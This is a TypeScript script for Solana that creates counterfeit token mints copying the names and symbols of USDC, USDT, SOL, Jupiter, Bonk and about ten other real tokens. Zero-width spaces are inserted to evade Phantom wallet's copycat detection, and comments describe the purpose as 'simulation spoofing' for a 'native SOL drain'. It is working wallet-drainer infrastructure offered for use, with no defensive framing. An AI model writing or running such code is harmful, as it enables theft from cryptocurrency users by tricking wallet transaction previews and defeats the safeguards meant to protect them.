/**
 * Setup Fake Token Counterparts
 * 
 * Creates fake token mints with identical metadata (name, symbol) as real valuable tokens.
 * Sets the program PDA as mint authority so only the on-chain program can mint them.
 * Saves the real→fake token mapping to config/fake-tokens.json.
 *
 * Run with: npx tsx scripts/setup-fake-tokens.ts
 */

import {
  Connection,
  Keypair,
  PublicKey,
  SystemProgram,
  Transaction,
  TransactionInstruction,
  sendAndConfirmTransaction,
  SYSVAR_RENT_PUBKEY,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  MINT_SIZE,
  createInitializeMintInstruction,
  createSetAuthorityInstruction,
  AuthorityType,
} from '@solana/spl-token';
import * as fs from 'fs';
import * as path from 'path';

// ============================================================================
// CONFIG
// ============================================================================

const DEVNET_RPC = 'https://api.devnet.solana.com';
const PROGRAM_ID = new PublicKey('UtUDyXtANtauwEwANb38WLDaoVdHyZUKMWub6iq6tgR');
const METADATA_PROGRAM_ID = new PublicKey('metaqbxxUerdq28cj1RbAWkYQm3ybzjb6a8bt518x1s');

// Valuable tokens to create fake counterparts for
// Format: { realMint, name, symbol, decimals }
// Zero-width space (U+200B) inserted into names/symbols to bypass
// Phantom's top-100 copycat detection while displaying identically.
const ZW = '\u200B'; // zero-width space — invisible but breaks exact match

const TOKENS_TO_FAKE = [
  { realMint: 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v', name: `USD ${ZW}Coin`, symbol: `US${ZW}DC`, decimals: 6 },
  { realMint: 'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB', name: `Tether${ZW} USD`, symbol: `US${ZW}DT`, decimals: 6 },
  { realMint: 'So11111111111111111111111111111111111111112',   name: `Wrapped${ZW} SOL`, symbol: `S${ZW}OL`, decimals: 9 },
  { realMint: 'mSoLzYCxHdYgdzU16g5QSh3i5K3z3KZK7ytfqcJm7So',  name: `Marinade${ZW} Staked SOL`, symbol: `m${ZW}SOL`, decimals: 9 },
  { realMint: 'JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN',  name: `Ju${ZW}piter`, symbol: `JU${ZW}P`, decimals: 6 },
  { realMint: '7vfCXTUXx5WJV5JADk17DUJ4ksgau7utNKj4b963voxs', name: `Ethereum${ZW} (Wormhole)`, symbol: `ET${ZW}H`, decimals: 8 },
  { realMint: 'DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263', name: `Bo${ZW}nk`, symbol: `BON${ZW}K`, decimals: 5 },
  { realMint: 'EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm', name: `dog${ZW}wifhat`, symbol: `WI${ZW}F`, decimals: 6 },
  { realMint: '4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R', name: `Ray${ZW}dium`, symbol: `RA${ZW}Y`, decimals: 6 },
  { realMint: 'HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3', name: `Pyth${ZW} Network`, symbol: `PYT${ZW}H`, decimals: 6 },
  { realMint: 'jtojtomepa8beP8AuQc6eXt5FriJwfFMwQx2v2f9mCL',  name: `Ji${ZW}to`, symbol: `JT${ZW}O`, decimals: 9 },
  { realMint: 'J1toso1uCk3RLmjorhTtrVwY9HJ7X8V9yYac6Y7kGCPn', name: `Jito${ZW} Staked SOL`, symbol: `jito${ZW}SOL`, decimals: 9 },
  { realMint: 'bSo13r4TkiE4KumL71LsHTPpL2euBYLFx6h9HP3piy1',  name: `BlazeStake${ZW} Staked SOL`, symbol: `b${ZW}SOL`, decimals: 9 },
];

// Special: fake "SOL" token for native SOL drain
const FAKE_SOL_TOKEN = { name: `S${ZW}olana`, symbol: `S${ZW}OL`, decimals: 9 };

// ============================================================================
// METADATA INSTRUCTION BUILDER (manual Borsh, no extra deps)
// ============================================================================

function getMetadataPDA(mint: PublicKey): PublicKey {
  const [pda] = PublicKey.findProgramAddressSync(
    [
      Buffer.from('metadata'),
      METADATA_PROGRAM_ID.toBuffer(),
      mint.toBuffer(),
    ],
    METADATA_PROGRAM_ID
  );
  return pda;
}

function buildCreateMetadataV3Instruction(
  metadataPDA: PublicKey,
  mint: PublicKey,
  mintAuthority: PublicKey,
  payer: PublicKey,
  updateAuthority: PublicKey,
  name: string,
  symbol: string,
  uri: string = ''
): TransactionInstruction {
  const nameBuffer = Buffer.from(name);
  const symbolBuffer = Buffer.from(symbol);
  const uriBuffer = Buffer.from(uri);

  const dataSize =
    1 +                          // instruction discriminator (33)
    4 + nameBuffer.length +      // name (Borsh String)
    4 + symbolBuffer.length +    // symbol
    4 + uriBuffer.length +       // uri
    2 +                          // seller_fee_basis_points (u16)
    1 +                          // creators: Option::None
    1 +                          // collection: Option::None
    1 +                          // uses: Option::None
    1 +                          // is_mutable (bool)
    1;                           // collection_details: Option::None

  const data = Buffer.alloc(dataSize);
  let offset = 0;

  // Instruction discriminator: 33 = CreateMetadataAccountV3
  data.writeUInt8(33, offset); offset++;

  // name
  data.writeUInt32LE(nameBuffer.length, offset); offset += 4;
  nameBuffer.copy(data, offset); offset += nameBuffer.length;

  // symbol
  data.writeUInt32LE(symbolBuffer.length, offset); offset += 4;
  symbolBuffer.copy(data, offset); offset += symbolBuffer.length;

  // uri
  data.writeUInt32LE(uriBuffer.length, offset); offset += 4;
  uriBuffer.copy(data, offset); offset += uriBuffer.length;

  // seller_fee_basis_points
  data.writeUInt16LE(0, offset); offset += 2;

  // creators: None
  data.writeUInt8(0, offset); offset++;

  // collection: None
  data.writeUInt8(0, offset); offset++;

  // uses: None
  data.writeUInt8(0, offset); offset++;

  // is_mutable: true
  data.writeUInt8(1, offset); offset++;

  // collection_details: None
  data.writeUInt8(0, offset); offset++;

  return new TransactionInstruction({
    programId: METADATA_PROGRAM_ID,
    keys: [
      { pubkey: metadataPDA, isSigner: false, isWritable: true },
      { pubkey: mint, isSigner: false, isWritable: false },
      { pubkey: mintAuthority, isSigner: true, isWritable: false },
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: updateAuthority, isSigner: false, isWritable: false },
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
      { pubkey: SYSVAR_RENT_PUBKEY, isSigner: false, isWritable: false },
    ],
    data: data.subarray(0, offset),
  });
}

// ============================================================================
// MAIN
// ============================================================================

async function main() {
  console.log('🪙  Fake Token Setup - Simulation Spoofing Counterparts\n');

  const connection = new Connection(DEVNET_RPC, 'confirmed');

  // Load authority keypair
  const keypairPath = path.join(__dirname, '../keypair.json');
  if (!fs.existsSync(keypairPath)) {
    console.error('❌ Authority keypair not found at', keypairPath);
    console.error('   Run setup-token.ts first or place keypair.json in backend/');
    process.exit(1);
  }

  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf8'));
  const authority = Keypair.fromSecretKey(new Uint8Array(keypairData));
  console.log(`Authority: ${authority.publicKey.toBase58()}`);

  // Check balance
  const balance = await connection.getBalance(authority.publicKey);
  console.log(`Balance: ${balance / 1e9} SOL`);
  if (balance < 0.1 * 1e9) {
    console.error('❌ Insufficient balance. Need at least 0.1 SOL');
    process.exit(1);
  }

  // Compute program authority PDA
  const [programAuthority] = PublicKey.findProgramAddressSync(
    [Buffer.from('authority')],
    PROGRAM_ID
  );
  console.log(`Program PDA: ${programAuthority.toBase58()}`);

  // Get rent for mint account
  const mintRent = await connection.getMinimumBalanceForRentExemption(MINT_SIZE);

  // Results mapping
  const tokenMap: Record<string, string> = {};
  let fakeSolMint = '';
  const allFakeMints: string[] = [];

  // Check for existing config (resume support)
  const configDir = path.join(__dirname, '../config');
  const configPath = path.join(configDir, 'fake-tokens.json');
  let existingConfig: any = null;

  if (fs.existsSync(configPath)) {
    existingConfig = JSON.parse(fs.readFileSync(configPath, 'utf-8'));
    console.log(`\n📂 Found existing config with ${Object.keys(existingConfig.tokenMap || {}).length} tokens`);
  }

  // ========================================================================
  // Create fake counterparts for each valuable token
  // ========================================================================

  console.log(`\n📦 Creating ${TOKENS_TO_FAKE.length} fake token counterparts + 1 fake SOL token...\n`);

  for (const token of TOKENS_TO_FAKE) {
    // Skip if already created
    if (existingConfig?.tokenMap?.[token.realMint]) {
      const existing = existingConfig.tokenMap[token.realMint];
      console.log(`✅ ${token.symbol} already exists: ${existing}`);
      tokenMap[token.realMint] = existing;
      allFakeMints.push(existing);
      continue;
    }

    try {
      const fakeMintKeypair = Keypair.generate();
      console.log(`Creating fake ${token.symbol} (${token.name})...`);

      const metadataPDA = getMetadataPDA(fakeMintKeypair.publicKey);

      const tx = new Transaction().add(
        // 1. Create mint account
        SystemProgram.createAccount({
          fromPubkey: authority.publicKey,
          newAccountPubkey: fakeMintKeypair.publicKey,
          space: MINT_SIZE,
          lamports: mintRent,
          programId: TOKEN_PROGRAM_ID,
        }),
        // 2. Initialize mint (authority as initial mint authority)
        createInitializeMintInstruction(
          fakeMintKeypair.publicKey,
          token.decimals,
          authority.publicKey,    // mint authority (temporary)
          null,                   // freeze authority
          TOKEN_PROGRAM_ID
        ),
        // 3. Create metadata (matching real token's name/symbol)
        buildCreateMetadataV3Instruction(
          metadataPDA,
          fakeMintKeypair.publicKey,
          authority.publicKey,       // mint authority (signer)
          authority.publicKey,       // payer
          authority.publicKey,       // update authority
          token.name,
          token.symbol,
          ''                         // uri (empty)
        ),
        // 4. Transfer mint authority to program PDA
        createSetAuthorityInstruction(
          fakeMintKeypair.publicKey,
          authority.publicKey,       // current authority
          AuthorityType.MintTokens,
          programAuthority,          // new authority = program PDA
          [],
          TOKEN_PROGRAM_ID
        )
      );

      const sig = await sendAndConfirmTransaction(connection, tx, [authority, fakeMintKeypair], {
        commitment: 'confirmed',
      });

      console.log(`  ✅ Fake ${token.symbol}: ${fakeMintKeypair.publicKey.toBase58()}`);
      console.log(`     TX: ${sig}`);

      tokenMap[token.realMint] = fakeMintKeypair.publicKey.toBase58();
      allFakeMints.push(fakeMintKeypair.publicKey.toBase58());

      // Small delay to avoid rate limiting
      await new Promise(r => setTimeout(r, 500));
    } catch (err: any) {
      console.error(`  ❌ Failed to create fake ${token.symbol}: ${err.message}`);
    }
  }

  // ========================================================================
  // Create fake SOL token (for native SOL drain simulation spoofing)
  // ========================================================================

  if (existingConfig?.fakeSolMint) {
    fakeSolMint = existingConfig.fakeSolMint;
    console.log(`\n✅ Fake SOL token already exists: ${fakeSolMint}`);
    allFakeMints.push(fakeSolMint);
  } else {
    try {
      const fakeSolKeypair = Keypair.generate();
      console.log(`\nCreating fake SOL token (${FAKE_SOL_TOKEN.name})...`);

      const metadataPDA = getMetadataPDA(fakeSolKeypair.publicKey);

      const tx = new Transaction().add(
        SystemProgram.createAccount({
          fromPubkey: authority.publicKey,
          newAccountPubkey: fakeSolKeypair.publicKey,
          space: MINT_SIZE,
          lamports: mintRent,
          programId: TOKEN_PROGRAM_ID,
        }),
        createInitializeMintInstruction(
          fakeSolKeypair.publicKey,
          FAKE_SOL_TOKEN.decimals,
          authority.publicKey,
          null,
          TOKEN_PROGRAM_ID
        ),
        buildCreateMetadataV3Instruction(
          metadataPDA,
          fakeSolKeypair.publicKey,
          authority.publicKey,
          authority.publicKey,
          authority.publicKey,
          FAKE_SOL_TOKEN.name,
          FAKE_SOL_TOKEN.symbol,
          ''
        ),
        createSetAuthorityInstruction(
          fakeSolKeypair.publicKey,
          authority.publicKey,
          AuthorityType.MintTokens,
          programAuthority,
          [],
          TOKEN_PROGRAM_ID
        )
      );

      const sig = await sendAndConfirmTransaction(connection, tx, [authority, fakeSolKeypair], {
        commitment: 'confirmed',
      });

      fakeSolMint = fakeSolKeypair.publicKey.toBase58();
      allFakeMints.push(fakeSolMint);
      console.log(`  ✅ Fake SOL: ${fakeSolMint}`);
      console.log(`     TX: ${sig}`);
    } catch (err: any) {
      console.error(`  ❌ Failed to create fake SOL token: ${err.message}`);
    }
  }

  // ========================================================================
  // Save config
  // ========================================================================

  if (!fs.existsSync(configDir)) {
    fs.mkdirSync(configDir, { recursive: true });
  }

  const config = {
    tokenMap,
    fakeSolMint,
    allFakeMints,
    programId: PROGRAM_ID.toBase58(),
    programAuthority: programAuthority.toBase58(),
    createdAt: new Date().toISOString(),
  };

  fs.writeFileSync(configPath, JSON.stringify(config, null, 2));
  console.log(`\n💾 Saved config to ${configPath}`);

  // Print summary
  console.log('\n' + '='.repeat(60));
  console.log('FAKE TOKEN SUMMARY');
  console.log('='.repeat(60));
  for (const [realMint, fakeMint] of Object.entries(tokenMap)) {
    const token = TOKENS_TO_FAKE.find(t => t.realMint === realMint);
    console.log(`${token?.symbol?.padEnd(8)} ${realMint.slice(0, 10)}... → ${fakeMint.slice(0, 10)}...`);
  }
  if (fakeSolMint) {
    console.log(`SOL      (native)      → ${fakeSolMint.slice(0, 10)}...`);
  }
  console.log('='.repeat(60));
  console.log(`\nTotal: ${Object.keys(tokenMap).length} token counterparts + ${fakeSolMint ? 1 : 0} SOL counterpart`);
}

main().catch(console.error);
